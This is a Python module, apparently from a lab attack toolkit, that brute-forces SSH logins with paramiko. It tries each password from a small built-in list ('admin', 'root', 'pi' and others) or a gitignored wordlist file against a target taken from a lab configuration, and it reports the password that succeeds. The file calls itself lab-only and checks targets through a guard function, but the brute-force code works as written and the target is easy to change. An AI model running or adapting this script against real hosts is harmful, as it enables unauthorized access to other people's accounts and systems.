# attacker/modules/auth.py — M2.2: SSH brute-force (tiny file wordlist) -> BRUTEFORCE. Lab-only.
import sys
from pathlib import Path

import paramiko

from attacker.modules.recon import load_lab, guard

WORDLIST = ["admin", "root", "pi", "test", "1234", "password"]   # fallback tiny list (demonstrative)
WORDLIST_FILE = Path("data/wordlist/ssh_lab.txt") # gitignored lab list (real pw off git)


def load_wordlist(path=WORDLIST_FILE):
    """Read passwords from a file (one per line, skip blanks/#comments); fallback to WORDLIST if missing."""
    if not path.exists():
        return WORDLIST
    return [l.strip() for l in path.read_text(encoding="utf-8", errors="ignore").splitlines()
            if l.strip() and not l.startswith("#")]


def ssh_brute(target, port=22, user="pi", passwords=WORDLIST, verbose=False):
    """Try each password on SSH; return the first that works, else None. Lab-only, tiny list."""
    for i, pw in enumerate(passwords, 1):
        cli = paramiko.SSHClient()
        cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            cli.connect(target, port=port, username=user, password=pw, timeout=3,
                        allow_agent=False, look_for_keys=False)   # don't use local keys/agent
            cli.close()
            if verbose:
                print(f"[{i}/{len(passwords)}] {pw!r} -> OK")
            return pw
        except paramiko.AuthenticationException:
            if verbose:
                print(f"[{i}/{len(passwords)}] {pw!r} -> fail")
            continue            # wrong password -> next
        except Exception:
            continue            # network/other -> skip, keep going
    return None


if __name__ == "__main__":
    lab = load_lab()
    target = guard(sys.argv[1] if len(sys.argv) > 1 else lab["lab"]["pi_ip"], lab)
    pw_list = load_wordlist()
    found = ssh_brute(target, lab["ports"]["ssh"], passwords=pw_list, verbose=True)
    print(f"{target}: ssh password {'FOUND: ' + found if found else 'not in wordlist'} "
          f"({len(pw_list)} tried)")